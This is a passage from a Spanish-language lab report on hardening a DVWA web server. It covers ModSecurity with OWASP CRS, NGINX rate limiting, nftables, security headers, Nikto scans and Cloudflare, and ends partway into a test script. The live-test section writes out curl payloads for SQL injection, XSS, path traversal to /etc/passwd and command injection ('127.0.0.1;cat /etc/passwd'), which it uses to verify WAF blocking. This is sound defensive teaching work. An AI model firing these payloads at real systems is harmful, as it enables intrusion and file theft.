sudo nginx -t && sudo systemctl restart nginx
```

### 8.3 Escaneo A: con protecciones

```
+ 8199 requests: 0 errors and 6 items reported on the remote host
+ End Time: 2026-11-30 20:16:12 (GMT1) (25 seconds)
```

Distribución de códigos HTTP durante el escaneo:

```bash
sudo grep "30/Nov/2026:20:1" /var/log/nginx/access.log | awk '{print $9}' | sort | uniq -c | sort -rn
```

| Código | Peticiones | % | Origen |
|---|---|---|---|
| **429** | 5464 | ~67 % | Rate-limit NGINX |
| **403** | 2412 | ~29 % | WAF ModSecurity |
| 404 | 262 | ~3 % | Recurso inexistente |
| 400 / 302 / 405 | 42 / 14 / 2 | <1 % | Varios |
| **200** | **1** | — | Única respuesta válida |

✅ El **96 % de las peticiones del escáner se cortaron** antes de llegar a PHP. Nikto solo pudo ver cabeceras ausentes (visibles en la primera respuesta) y **no descubrió ningún archivo ni directorio**.

### 8.4 Escaneo B: sin protecciones

```
+ [013587] /: Suggested security header missing: strict-transport-security.
+ [013587] /: Suggested security header missing: x-content-type-options.
+ [013587] /: Suggested security header missing: permissions-policy.
+ [013587] /: Suggested security header missing: referrer-policy.
+ [006333] /login.php: Admin login page/section found.
+ [006530] /.git/index: Git Index file may contain directory listing information.
+ [006609] /.git/HEAD: Git HEAD file found. Full repo details may be present.
+ [006807] /.git/config: Git config file found. Infos about repo details may be present.
+ [007224] /.gitignore: .gitignore file found. It is possible to grasp the directory structure.
+ [007279] /.dockerignore: .dockerignore file found. ...
+ [007342] /: X-Frame-Options header is deprecated and was replaced with ... frame-ancestors.
+ [007352] /: The X-Content-Type-Options header is not set. ...
+ 8202 requests: 0 errors and 12 items reported on the remote host
```

### 8.5 Informe de vulnerabilidades

| # | Vulnerabilidad / problema | Evidencia | Posibles consecuencias | Medida correctora | Severidad |
|---|---|---|---|---|---|
| 1 | **Repositorio `.git` expuesto** | `/.git/config`, `/.git/HEAD`, `/.git/index` accesibles (Nikto 006530, 006609, 006807) | Reconstrucción completa del código fuente con herramientas como *git-dumper*: historial, credenciales olvidadas en commits, rutas internas, lógica de la aplicación para buscar fallos | Bloquear archivos ocultos en NGINX; no desplegar `.git` en el webroot (usar `git archive` o CI/CD) | **Alta** |
| 2 | `.gitignore` / `.dockerignore` expuestos | Nikto 007224, 007279 | Revelan la estructura de directorios y qué archivos sensibles existen (`config/*.php`, `.env`…) | Misma regla de archivos ocultos | Media |
| 3 | Página de login localizada | `/login.php` (Nikto 006333) | Objetivo de fuerza bruta / *credential stuffing* | Rate-limit (aplicado), bloqueo tras N intentos, MFA, credenciales por defecto cambiadas | Media |
| 4 | Falta `X-Content-Type-Options` | Cabecera ausente | *MIME sniffing*: un archivo subido (p. ej. `.txt` con JS) podría interpretarse como script | `X-Content-Type-Options: nosniff` | Baja-Media |
| 5 | Falta `Referrer-Policy` | Cabecera ausente | Fuga de URLs internas (con parámetros o tokens) a sitios externos | `Referrer-Policy: strict-origin-when-cross-origin` | Baja |
| 6 | Falta `Permissions-Policy` | Cabecera ausente | Un script inyectado podría solicitar cámara, micrófono o geolocalización | `Permissions-Policy: geolocation=(), camera=(), microphone=()` | Baja |
| 7 | Falta HSTS / servicio sin HTTPS | Cabecera ausente; servicio en HTTP | Credenciales y cookies en claro en la red; ataques MitM / *SSL stripping* | Certificado TLS (Let's Encrypt o CA interna) + `Strict-Transport-Security` | **Alta** (en producción) |
| 8 | Aplicación intrínsecamente vulnerable (SQLi, XSS…) | Confirmado por las pruebas del apartado 5 | Compromiso de la BD y de las sesiones si el WAF se desactiva o se elude | Corregir el código (consultas preparadas, escapado de salida). El WAF y la CSP solo mitigan | **Alta** |

### 8.6 Aplicación de medidas correctoras

Se añaden las cabeceras y el bloqueo de archivos ocultos al virtual host de DVWA:

```nginx
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "geolocation=(), camera=(), microphone=()" always;

location ~ /\.(?!well-known) {
    return 404;
}
```

> Se devuelve **404** (no 403) para no confirmar al atacante que el archivo existe. La excepción `.well-known` permite futuros certificados Let's Encrypt.

**Verificación:**

```bash
for f in .git/config .git/HEAD .gitignore .dockerignore; do
  echo "$f -> $(curl -s -o /dev/null -w '%{http_code}' http://192.168.6.123/$f)"
done
curl -sI http://192.168.6.123/login.php | grep -iE 'content-security|x-content-type|referrer|permissions'
```

```
.git/config -> 404
.git/HEAD -> 404
.gitignore -> 404
.dockerignore -> 404
Content-Security-Policy: default-src 'self'; script-src 'self'; ...
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: geolocation=(), camera=(), microphone=()
```

### 8.7 Escaneo C: tras las correcciones (sin WAF ni rate-limit)

```
+ [013587] /: Suggested security header missing: strict-transport-security.
+ [006333] /login.php: Admin login page/section found.
+ [007342] /: X-Frame-Options header is deprecated and was replaced with ... frame-ancestors.
+ 8200 requests: 0 errors and 3 items reported on the remote host
```

| Hallazgo restante | Motivo |
|---|---|
| Falta HSTS | Solo tiene sentido con HTTPS. Queda como recomendación (TLS + HSTS). |
| `/login.php` encontrado | Informativo: el login debe existir. Mitigado con rate-limit. |
| Aviso X-Frame-Options | Solo una nota de que la cabecera está obsoleta. Ya cubierto por `frame-ancestors 'none'` en la CSP. |

### 8.8 Comparativa de los tres escaneos

| | A (protegido) | B (sin protección) | C (corregido, sin WAF) |
|---|---|---|---|
| Peticiones | 8199 | 8202 | 8200 |
| Hallazgos | 6 | **12** | **3** |
| Archivos sensibles | 0 (no pudo mirar) | `.git`, `.gitignore`, `.dockerignore` | 0 (corregido) |
| Cabeceras ausentes | 5 | 5 | 1 (HSTS) |

> ⚠️ **La ausencia de alertas no demuestra que la aplicación sea segura.** El escaneo A daba 6 hallazgos *porque el escáner no podía ver*, no porque no hubiera problemas: con las protecciones desactivadas aparecía el repositorio `.git` expuesto. Además, Nikto es un escáner de **servidor/configuración**: no prueba a fondo las vulnerabilidades de lógica de la aplicación (SQLi/XSS de DVWA siguen ahí). Para eso harían falta herramientas como OWASP ZAP, sqlmap o una auditoría manual.

---

## 9. (F) Protección externa: Cloudflare

### 9.1 Preguntas

**¿Qué función desempeña Cloudflare como CDN?**
Cloudflare actúa como **proxy inverso** delante del servidor de origen: el DNS del dominio apunta a sus IPs, no a las nuestras. Almacena en caché el contenido estático en sus centros de datos repartidos por todo el mundo y lo sirve desde el más cercano al usuario (red **Anycast**). Así se reduce la latencia, el consumo de ancho de banda y la carga del origen, y se oculta la IP real del servidor.

**¿Cómo puede ayudar a proteger una web frente a ataques DDoS?**
- **Capacidad:** su red tiene una capacidad muy superior a la de cualquier servidor individual; el tráfico de ataque se reparte entre todos sus centros gracias a Anycast y se absorbe en el borde.
- **Filtrado L3/L4:** descarta inundaciones SYN, UDP, amplificación DNS/NTP… antes de que lleguen a nuestro enlace.
- **Filtrado L7:** detecta inundaciones HTTP mediante análisis de comportamiento, reputación de IPs, *challenges* (JavaScript, CAPTCHA/Turnstile) y rate limiting.
- **Ocultación del origen:** si el atacante no conoce nuestra IP, solo puede atacar a Cloudflare.

**¿Qué función realiza su WAF?**
Inspecciona las peticiones HTTP/HTTPS en el borde y las bloquea, desafía o registra según:
- **Reglas gestionadas** por Cloudflare (vulnerabilidades conocidas, CVEs recientes).
- **OWASP Core Ruleset** adaptado (el mismo concepto de *anomaly scoring* que usamos con ModSecurity).
- **Reglas personalizadas** (por país, ASN, ruta, cabecera…).
- **Rate limiting** y **gestión de bots**.

Es conceptualmente lo mismo que ModSecurity + CRS, pero ejecutado **antes** de que el tráfico llegue a nuestra red.

**¿Qué ventajas ofrece un servicio de protección externo?**
- El ataque **no consume nuestros recursos** (ancho de banda, CPU, conexiones).
- Protege frente a **DDoS volumétricos**, imposibles de parar desde el propio servidor.
- **Escalabilidad** prácticamente ilimitada sin invertir en hardware.
- **Reglas mantenidas** por un equipo especializado y actualizadas ante nuevas vulnerabilidades (*virtual patching*).
- **Inteligencia de amenazas** compartida a partir del tráfico de millones de sitios.
- Extras: TLS gestionado, caché, HTTP/3, analítica.

**¿Qué diferencias hay entre Cloudflare y ModSecurity en nuestro servidor?**

| Aspecto | Cloudflare | ModSecurity local |
|---|---|---|
| Ubicación | Borde de Internet, antes de nuestra red | En nuestro servidor |
| DDoS volumétrico | Lo absorbe | No: el enlace se satura antes |
| Consumo de recursos propios | Ninguno | CPU/RAM del servidor |
| Control y personalización | El que permita el plan contratado | Total (reglas, exclusiones, paranoia) |
| Visibilidad / logs | Panel del proveedor (según plan) | Logs completos propios (audit log) |
| Privacidad | Descifra el TLS en su red | Los datos no salen de nuestra infraestructura |
| Bypass | Posible si se descubre la IP de origen | No se puede saltar (está en el servidor) |
| Coste / mantenimiento | Servicio de pago (hay plan gratuito); gestionado | Gratuito; lo mantenemos nosotros |
| Dependencia | De un tercero (si cae, afecta al servicio) | Solo de nuestra infraestructura |

**Conclusión:** no son excluyentes. Lo recomendable es **usar ambos**: Cloudflare como primera línea (DDoS, caché, WAF genérico) y ModSecurity como segunda línea (reglas específicas de la aplicación y protección si se elude Cloudflare). Además, en nftables solo se aceptarían conexiones al 80/443 desde los **rangos de IP publicados por Cloudflare**, para que nadie pueda saltárselo atacando directamente la IP de origen.

### 9.2 Esquema del flujo de tráfico con Cloudflare

```
 ┌──────────┐
 │ Usuario  │
 └────┬─────┘
      │ 1. Resuelve www.webdragos.com
      ▼
 ┌──────────────────────┐
 │  DNS de Cloudflare   │  Registro A/CNAME en modo "proxied" (nube naranja)
 │  → IP Anycast de CF  │  → nunca devuelve la IP real del origen
 └────┬─────────────────┘
      │ 2. HTTPS hacia el centro de datos (PoP) más cercano
      ▼
 ┌──────────────────────────────────────────────────────────┐
 │            EDGE DE CLOUDFLARE (proxy inverso)            │
 │                                                          │
 │  a) Mitigación DDoS L3/L4  ── descarta floods SYN/UDP     │
 │  b) Mitigación DDoS L7     ── challenges, reputación      │
 │  c) WAF                    ── reglas gestionadas + OWASP  │
 │  d) Rate limiting / Bots                                  │
 │  e) Caché CDN ──── ¿HIT? ──── SÍ ──▶ responde al usuario  │
 │        │ NO (contenido dinámico o no cacheado)            │
 └────────┼─────────────────────────────────────────────────┘
          │ 3. Solo tráfico limpio, desde IPs de Cloudflare
          ▼
 ┌──────────────────────────────────────────────────────────┐
 │              NUESTRA INFRAESTRUCTURA (origen)            │
 │                                                          │
 │  nftables  ── accept 80/443 SOLO desde rangos de CF       │
 │     ▼                                                    │
 │  NGINX     ── limit_req                                  │
 │     ▼                                                    │
 │  ModSecurity + OWASP CRS  (segunda línea de WAF)         │
 │     ▼                                                    │
 │  Cabeceras: CSP, nosniff, Referrer/Permissions-Policy    │
 │     ▼                                                    │
 │  PHP-FPM (aplicación) ──▶ MariaDB                        │
 └────────┬─────────────────────────────────────────────────┘
          │ 4. Respuesta → Cloudflare (la cachea si procede)
          ▼
      Usuario
```

---

## 10. Incidencias encontradas y solución

Documentar los problemas reales es parte del trabajo técnico.

### 10.1 `nginx: orden no encontrada`

- **Causa:** el binario está en `/usr/sbin`, fuera del PATH de usuarios normales.
- **Solución:** usar `sudo nginx -v` / `sudo nginx -t`.

### 10.2 Error al cargar `modsecurity.conf`

```
[emerg] "modsecurity_rules_file" directive Rules error. File: /etc/nginx/modsec/modsecurity.conf.
Line: 85. Column: 265. Expecting a variable, got: : MULTIPART_DUPLICATE_PART_HEADER}
```

- **Causa:** el `modsecurity.conf-recommended` descargado de la rama principal de GitHub usa la variable `MULTIPART_DUPLICATE_PART_HEADER`, que la versión de libmodsecurity3 empaquetada en Debian 13 todavía no reconoce. **Incompatibilidad entre la versión del motor y la de su configuración.**
- **Solución:** eliminar la referencia (solo afecta al texto del mensaje de la regla 200003, que sigue validando igual):
  ```bash
  sudo sed -i 's/%{MULTIPART_DUPLICATE_PART_HEADER}//' /etc/nginx/modsec/modsecurity.conf
  ```
- **Lección:** en producción, usar versiones de configuración que correspondan a la versión del motor instalada.

### 10.3 Respuestas 404 y cambios que "no se aplicaban"

- **Síntoma:** tras `systemctl reload nginx`, DVWA seguía dando 404 y la cabecera CSP no aparecía.
- **Causa:** el `reload` no llegó a aplicar la nueva configuración (en el error.log no aparecía la recarga).
- **Solución:** `sudo systemctl restart nginx` y comprobar con `ps -eo pid,ppid,user,cmd | grep [n]ginx` que solo queda **un** proceso master.

### 10.4 Las alertas de ModSecurity no aparecían en `error.log`

- **Causa:** `error_log` estaba en nivel `error` y las alertas de DetectionOnly son de nivel inferior.
- **Solución:** consultar `modsec_audit.log` (que sí las registraba) y bajar el nivel de `error_log` a `warn`. Además, crear el audit log con propietario `www-data`, ya que lo escriben los workers.

### 10.5 Conflicto de `server_name`

```
[warn] conflicting server name "web1.webdragos.local" on 0.0.0.0:80, ignored
```

- **Causa:** dos virtual hosts (`web1` y `web1.webdragos.local`) declaran el mismo `server_name`; NGINX solo usa el primero.
- **Detectado también:** `web1.webdragos.local` apuntaba a `php8.3-fpm.sock`, inexistente → corregido a `php8.4-fpm.sock`.
- **Pendiente:** renombrar uno de los dos (p. ej. `web1php.webdragos.local`).

### 10.6 Fallos intermitentes de DNS (`Could not resolve host: github.com`)

- **Diagnóstico:**
  - `ping 1.1.1.1` funcionaba → había salida a Internet.
  - `dig @1.1.1.1`, `@8.8.8.8`, `@192.168.111.1`, `@10.0.2.3` y `@127.0.0.1` respondían todos → no había bloqueo de DNS.
  - `getent ahostsv4 github.com` fallaba, pero `getent ahostsv6` funcionaba → el fallo estaba en el resolvedor de glibc.
- **Causa:** glibc envía las consultas **A y AAAA en paralelo desde el mismo socket**; el NAT de VirtualBox pierde una de las respuestas. `dig` hace una sola consulta y por eso nunca fallaba.
- **Solución:** opción `single-request-reopen`, y evitar que `dhcpcd` sobrescriba el archivo:
  ```bash
  echo "nohook resolv.conf" | sudo tee -a /etc/dhcpcd.conf
  sudo tee /etc/resolv.conf > /dev/null <<'EOF'
  nameserver 1.1.1.1
  nameserver 8.8.8.8
  nameserver 192.168.111.1
  options single-request-reopen timeout:2 attempts:3
  EOF
  sudo chattr +i /etc/resolv.conf       # revertir con: sudo chattr -i /etc/resolv.conf
  ```
- **Resultado:** 10/10 resoluciones correctas.

### 10.7 Nikto: `Required module not found: XML::Writer`

- **Solución:** `sudo apt install libxml-writer-perl`. Regla general: el módulo `Modulo::Nombre` está en el paquete `libmodulo-nombre-perl`.

### 10.8 `curl` devuelve `000` en un panel nuevo

- **Síntoma:** `curl -s -o /dev/null -w '%{http_code}\n' $S/login.php` devuelve `000`.
- **Causa:** `000` significa que `curl` ni siquiera llegó a conectar. Cada pestaña o panel del terminal es una sesión distinta, y en el panel nuevo la variable `$S` estaba vacía, así que `curl` recibió solo `/login.php`, sin IP.
- **Solución:** definir la variable en cada sesión antes de lanzar las pruebas:
  ```bash
  S=http://192.168.6.123
  echo $S
  ```

### 10.9 Líneas `directory index ... is forbidden` en el error.log

```
[error] directory index of "/var/www/dvwa/docs/" is forbidden, client: 192.168.6.123, request: "GET /docs/ HTTP/1.1"
```

- **No es un fallo:** son intentos de Nikto de **listar el contenido de directorios** (`/docs/`, `/config/`, `/database/`, `/tests/`). NGINX tiene el listado de directorios desactivado (sin `autoindex on`), así que lo deniega. Es una protección más frente al escaneo de directorios.

---

## 11. Conclusiones

### 11.1 Nivel de protección conseguido

Se ha implementado una arquitectura de **defensa en profundidad** sin modificar el código fuente de la aplicación, tal como pedía el escenario:

| Capa | Mecanismo | Amenaza cubierta | Resultado demostrado |
|---|---|---|---|
| Red (L3/L4) | nftables: servicio solo en LAN + anti-flood por IP | Exposición, inundación de conexiones | Puerto 80 cerrado hacia `enp0s3`; set dinámico `http_flood` |
| Aplicación (L7) | NGINX `limit_req` | Exceso de peticiones, escaneos | 60 peticiones → 27×200 / 33×429 |
| WAF | ModSecurity v3 + OWASP CRS 4 (861 reglas) | SQLi, XSS, LFI, RCE, backups | 4/5 peticiones maliciosas bloqueadas con 403 |
| Configuración | Bloqueo de archivos ocultos | Fuga de `.git`, `.env` | `.git/config` → 404 |
| Navegador | CSP + cabeceras de seguridad | XSS, clickjacking, MIME sniffing | Scripts inline y externos rechazados por el navegador |
| Global | Escaneo Nikto | Reconocimiento automatizado | 96 % de peticiones del escáner cortadas; hallazgos reales 12 → 3 |

### 11.2 Limitaciones de la solución

1. **Las vulnerabilidades siguen en el código.** DVWA sigue siendo vulnerable a SQLi y XSS; el WAF y la CSP solo dificultan la explotación. Un bypass del WAF (codificación, variante no contemplada) o un cambio de configuración dejaría la aplicación expuesta.
2. **El WAF no detecta todo.** No detecta peticiones a rutas inexistentes (prueba 4), ataques de lógica de negocio (IDOR, abuso de funcionalidades) ni escaneos lentos que no superen el rate-limit.
3. **Falsos positivos.** La regla 920350 suma puntos a todo el tráfico que accede por IP. En producción habría que ajustar reglas y exclusiones durante un periodo en DetectionOnly.
4. **Sin HTTPS.** Credenciales y cookies viajan en claro; no se puede usar HSTS. Es la principal mejora pendiente.
5. **Sin protección contra DDoS volumétrico.** nftables y NGINX actúan cuando el tráfico ya ha llegado; un ataque que sature el enlace no se puede parar desde el servidor → haría falta un servicio externo tipo Cloudflare.
6. **Rate-limit por IP.** No protege frente a ataques distribuidos desde muchas IPs (botnets) y puede afectar a muchos usuarios legítimos detrás de un mismo NAT (empresa, universidad).
7. **CRS en versión de desarrollo** (`4.32.0-dev`, clonado de la rama principal). En producción se fijaría una versión estable (`git clone --branch v4.x.y`).
8. **Monitorización manual.** Los logs se revisan a mano; en un entorno real se enviarían a un SIEM (Wazuh, ELK) con alertas.

### 11.3 Mejoras propuestas

- Certificado TLS + redirección HTTP→HTTPS + HSTS.
- Corrección del código de la aplicación (consultas preparadas, escapado de salida).
- Fijar una versión estable del CRS y crear exclusiones específicas tras un periodo de observación.
- Fail2ban leyendo el `error.log` para banear en nftables las IPs que acumulan 403/429.
- Cloudflare (o similar) delante del servidor, aceptando en nftables solo sus rangos de IP.
- Centralizar los logs en un SIEM.
- Eliminar el `.git` del webroot y desplegar con `git archive` o CI/CD.

---

## 12. Anexo: archivos de configuración finales

### 12.1 `/etc/nginx/sites-available/dvwa`

```nginx
server {
    listen 192.168.6.123:80;
    server_name _;
    root /var/www/dvwa;
    index index.php;

    # Cabeceras de seguridad
    add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Referrer-Policy "strict-origin-when-cross-origin" always;
    add_header Permissions-Policy "geolocation=(), camera=(), microphone=()" always;

    # Bloquear archivos ocultos (.git, .env, .gitignore, .dockerignore...)
    location ~ /\.(?!well-known) {
        return 404;
    }

    location / {
        try_files $uri $uri/ =404;
    }

    location ~ \.php$ {
        include snippets/fastcgi-php.conf;
        fastcgi_pass unix:/run/php/php8.4-fpm.sock;
    }
}
```

### 12.2 `/etc/nginx/conf.d/modsecurity.conf`

```nginx
modsecurity on;
modsecurity_rules_file /etc/nginx/modsec/main.conf;
```

### 12.3 `/etc/nginx/conf.d/ratelimit.conf`

```nginx
limit_req_zone $binary_remote_addr zone=porip:10m rate=10r/s;
limit_req zone=porip burst=20 nodelay;
limit_req_status 429;
limit_req_log_level warn;
```

### 12.4 `/etc/nginx/modsec/main.conf`

```apache
Include /etc/nginx/modsec/modsecurity.conf
Include /etc/nginx/modsec/crs/crs-setup.conf
Include /etc/nginx/modsec/crs/rules/*.conf
```

### 12.5 `/etc/nginx/modsec/modsecurity.conf` (directivas modificadas)

```apache
SecRuleEngine On
SecAuditEngine RelevantOnly
SecAuditLogParts ABIJDEFHZ
SecAuditLog /var/log/nginx/modsec_audit.log
```

### 12.6 `/etc/nftables.conf` (tabla `inet filter`)

```nft
table inet filter {
        set http_flood {
                type ipv4_addr
                size 65535
                flags dynamic,timeout
                timeout 1m
        }

        chain input {
                type filter hook input priority filter; policy drop;
                iif "lo" accept
                ct state established,related accept
                ct state invalid drop
                tcp dport 22 ct state new accept
                icmp type echo-request accept
                meta l4proto ipv6-icmp accept
                iifname "enp0s8" udp dport 67 accept
                iifname "enp0s8" tcp dport 53 accept
                iifname "enp0s8" udp dport 53 accept
                iifname "enp0s8" tcp dport { 80, 443 } ct state new add @http_flood { ip saddr limit rate over 30/second burst 60 packets } counter drop
                iifname "enp0s8" tcp dport { 80, 443 } ct state new accept
                limit rate 5/minute burst 5 packets log prefix "NFT-DROP: "
        }

        chain forward {
                type filter hook forward priority filter; policy drop;
                ct state established,related accept
                ct state invalid drop
                iifname "enp0s8" oifname "enp0s3" accept
        }

        chain output {
                type filter hook output priority filter; policy accept;
        }
}

table ip nat {
        chain postrouting {
                type nat hook postrouting priority srcnat; policy accept;
                oifname "enp0s3" masquerade
        }
}
```

### 12.7 `/etc/resolv.conf`

```
nameserver 1.1.1.1
nameserver 8.8.8.8
nameserver 192.168.111.1
options single-request-reopen timeout:2 attempts:3
```

### 12.8 Evidencias generadas (`~/evidencias/`)

| Archivo | Contenido |
|---|---|
| `audit_detectiononly.log` | Log de auditoría de las pruebas en DetectionOnly |
| `audit_bloqueo.log` | Log de auditoría de las pruebas en modo bloqueo |
| `nikto_protegido.htm/.txt` | Escaneo A |
| `nikto_sinproteccion.htm/.txt` | Escaneo B |
| `nikto_corregido.htm/.txt` | Escaneo C |

### 12.9 Comandos útiles de consulta

```bash
# Reglas disparadas (resumen)
sudo grep -oE '\[id "[0-9]+"\]|\[msg "[^"]+"\]' /var/log/nginx/modsec_audit.log | sort | uniq -c

# Bloqueos del WAF en tiempo real
sudo tail -f /var/log/nginx/error.log | grep --line-buffered "Access denied"

# Rate-limit por IP
sudo grep "limiting requests" /var/log/nginx/error.log | grep -oE 'client: [0-9.]+' | sort | uniq -c

# Códigos HTTP servidos
sudo awk '{print $9}' /var/log/nginx/access.log | sort | uniq -c | sort -rn

# Estado del anti-flood de nftables
sudo nft list set inet filter http_flood
```

---

## 13. Anexo: pruebas en tiempo real y scripts de verificación

### 13.1 Ver un log en tiempo real

`tail -f` deja el archivo abierto y muestra cada línea nueva según se escribe. Se sale con **Ctrl+C**.

```bash
sudo tail -F /var/log/nginx/error.log
```

| Opción | Efecto |
|---|---|
| `-f` | Sigue el archivo mientras se escribe |
| `-F` | Igual, pero sigue funcionando si el log se rota o se vacía (p. ej. con `truncate`). **Recomendado** |
| `-n 0` | Empieza sin mostrar el histórico: solo lo nuevo |

Vistas útiles para la práctica:

```bash
# Solo bloqueos del WAF
sudo tail -F /var/log/nginx/error.log | grep --line-buffered "Access denied"

# Solo rate-limit
sudo tail -F /var/log/nginx/error.log | grep --line-buffered "limiting requests"

# Bloqueos resumidos: motivo + regla + mensaje + petición
sudo tail -n 0 -F /var/log/nginx/error.log | grep --line-buffered -oE 'Access denied|limiting requests|\[id "[0-9]+"\]|\[msg "[^"]+"\]|request: "[^"]+"'

# Todas las peticiones con su código HTTP
sudo tail -F /var/log/nginx/access.log

# Log de auditoría completo de ModSecurity
sudo tail -F /var/log/nginx/modsec_audit.log

# Varios logs a la vez
sudo tail -F /var/log/nginx/access.log /var/log/nginx/error.log

# Paquetes descartados por nftables (prefijo NFT-DROP)
sudo journalctl -kf | grep --line-buffered "NFT-DROP"

# Kea DHCP: concesiones de IP en directo
sudo journalctl -u kea-dhcp4-server -f
```

> ⚠️ Cuando se encadena `grep` detrás de `tail -F` hay que poner `--line-buffered`. Sin él, `grep` acumula la salida y parece que no llega nada.

### 13.2 Montaje de la prueba en vivo

En Windows Terminal, **Alt+Shift+D** divide la ventana en dos paneles (cada uno con su propia sesión SSH):

| Panel | Función |
|---|---|
| **Superior** | Log en vivo (vistas de 13.1) |
| **Inferior** | Lanzar ataques con `curl` o el escáner |

> Cada panel es una sesión independiente: hay que definir `S=http://192.168.6.123` en el panel donde se lanzan los ataques (ver incidencia 10.8).

**Panel superior:**

```bash
sudo tail -n 0 -F /var/log/nginx/error.log | grep --line-buffered -oE 'Access denied|limiting requests|\[id "[0-9]+"\]|\[msg "[^"]+"\]|request: "[^"]+"'
```

**Panel inferior:** lanzar los ataques **de uno en uno** y observar el panel superior tras cada uno.

```bash
S=http://192.168.6.123
echo $S

# 1. Normal → 200 (no aparece nada en el log: correcto)
curl -s -o /dev/null -w '%{http_code}\n' $S/login.php

# 2. SQL Injection → 403
curl -s -o /dev/null -w '%{http_code}\n' -G $S/login.php --data-urlencode "id=1' OR '1'='1"

# 3. XSS → 403
curl -s -o /dev/null -w '%{http_code}\n' -G $S/login.php --data-urlencode "q=<script>alert(1)</script>"

# 4. Path traversal → 403
curl -s -o /dev/null -w '%{http_code}\n' -G $S/login.php --data-urlencode "file=../../../../etc/passwd"

# 5. Backup → 403
curl -s -o /dev/null -w '%{http_code}\n' $S/backup.sql

# 6. Escáner (User-Agent de Nikto) → 403
curl -s -o /dev/null -w '%{http_code}\n' -A "Nikto/2.6.1" $S/login.php

# 7. Inyección de comandos → 403
curl -s -o /dev/null -w '%{http_code}\n' -G $S/login.php --data-urlencode "ip=127.0.0.1;cat /etc/passwd"

# 8. Ruta admin inexistente → 404 (no aparece nada: el WAF no lo detecta)
curl -s -o /dev/null -w '%{http_code}\n' $S/admin/panel-inexistente

# 9. Ráfaga de 40 peticiones → 200 … 200 429 429 … y cascada de "limiting requests"
for i in $(seq 1 40); do curl -s -o /dev/null -w '%{http_code} ' $S/login.php; done; echo
```

Ejemplo de lo que aparece en el panel superior con el ataque 2:

```
Access denied
[id "942100"]
[msg "SQL Injection Attack Detected via libinjection"]
[id "949110"]
[msg "Inbound Anomaly Score Exceeded (Total Score: 8)"]
request: "GET /login.php?id=1%27+OR+%271%27%3D%271 HTTP/1.1"
```

### 13.3 Escaneo con Nikto en vivo

**Panel inferior:**

```bash
# Comando básico (el usado en la prueba en vivo)
perl ~/nikto/program/nikto.pl -h http://192.168.6.123

# Variante detallada: muestra cada prueba que lanza Nikto
perl ~/nikto/program/nikto.pl -h http://192.168.6.123 -Display V

# Variante que guarda el informe como evidencia
perl ~/nikto/program/nikto.pl -h http://192.168.6.123 -o ~/evidencias/nikto_envivo.htm -Format htm
```

| Opción | Significado |
|---|---|
| `-h` | Host u URL objetivo |
| `-Display V` | Modo *verbose*: muestra cada petición de prueba. Sin ella, solo los hallazgos |
| `-o` / `-Format htm` | Guarda el informe en un archivo HTML |
| `-maxtime 10m` | Duración máxima del escaneo |

**Panel superior**, elegir una vista:

```bash
# Opción 1: cada petición con su código HTTP (cascada de 429 / 403 / 404)
sudo tail -n 0 -F /var/log/nginx/access.log | awk '{print $9, $7}'

# Opción 2: solo lo que bloquea el WAF, con la regla
sudo tail -n 0 -F /var/log/nginx/error.log | grep --line-buffered "Access denied" | grep --line-buffered -oE '\[id "[0-9]+"\]|\[msg "[^"]+"\]' | paste - -

# Opción 3: marcador en vivo por código HTTP (se actualiza cada segundo)
sudo bash -c 'L=$(wc -l < /var/log/nginx/access.log); watch -n1 "tail -n +$((L+1)) /var/log/nginx/access.log | awk '\''{print \$9}'\'' | sort | uniq -c | sort -rn"'
```

Resultado esperado con las protecciones activas: Nikto termina con unos 6 hallazgos (solo cabeceras) y el marcador acaba en torno a **~5.500 × 429** (rate-limit) y **~2.400 × 403** (WAF), como en el escaneo A del apartado 8.3.

### 13.4 Scripts de verificación automática

Se han preparado dos scripts que comprueban toda la práctica y marcan cada prueba como **[OK]** (verde) o **[FALLO]** (rojo). La salida se guarda en `~/evidencias/`.

| Script | Dónde se ejecuta | Qué comprueba |
|---|---|---|
| `test_servidor.sh` | En el maestro: `sudo bash test_servidor.sh` | Servicios activos (NGINX, PHP, MariaDB, nftables, Kea, BIND); `nginx -t`, un único master, `SecRuleEngine On`, reglas CRS cargadas; nftables (set `http_flood`, `policy drop`, NAT); DNS; peticiones legítimas que **no** deben bloquearse; más de 25 ataques (SQLi GET/POST/UNION/SLEEP, XSS script/img/svg/javascript:, LFI, RCE, RFI, User-Agents de Nikto y sqlmap); backups y archivos ocultos; cabeceras y CSP en 5/5 respuestas; rate-limit; resumen de logs |
| `test_cliente.sh` | En una VM de la LAN: `bash test_cliente.sh` (requiere `curl` y `apache2-utils`) | IP por Kea y conectividad con el maestro; las 5 pruebas del enunciado + backup; ataques adicionales; cabeceras; rate-limit desde la LAN; flood con `ab` para activar el anti-flood de nftables; lista de pruebas manuales en el navegador |

El código completo de ambos está en los apartados **13.5** y **13.6**. Para copiarlos a la VM:

```bash
nano ~/test_servidor.sh      # pegar el contenido, Ctrl+O, Enter, Ctrl+X
sudo bash ~/test_servidor.sh
```

> Algún ataque adicional puede no bloquearse porque el CRS en nivel de paranoia 1 no lo puntúa lo suficiente. No es necesariamente un error: es un buen ejemplo de que **no todo se detecta** y se comenta en el informe.

### 13.5 Código completo: `test_servidor.sh`

```bash
#!/usr/bin/env bash
# =====================================================================
#  A1-SegWeb — Batería de pruebas COMPLETA (lado servidor / maestro)
#  Uso:   sudo bash test_servidor.sh [URL]
#  Por defecto URL = http://192.168.6.123
#  Guarda la salida en ~/evidencias/test_servidor_FECHA.txt
# =====================================================================

S="${1:-http://192.168.6.123}"
USR="${SUDO_USER:-$USER}"
HOME_USR=$(getent passwd "$USR" | cut -d: -f6)
EVID="$HOME_USR/evidencias"
mkdir -p "$EVID"
OUT="$EVID/test_servidor_$(date +%F_%H%M).txt"
PASS=0; FAIL=0

ok()  { printf "  \e[32m[OK]\e[0m    %s\n" "$1"; PASS=$((PASS+1)); }
ko()  { printf "  \e[31m[FALLO]\e[0m %s\n" "$1"; FAIL=$((FAIL+1)); }
info(){ printf "  \e[33m[INFO]\e[0m  %s\n" "$1"; }
sec() { printf "\n\e[1;34m==================== %s ====================\e[0m\n" "$1"; }
code(){ curl -s -o /dev/null --max-time 10 -w '%{http_code}' "$@"; }
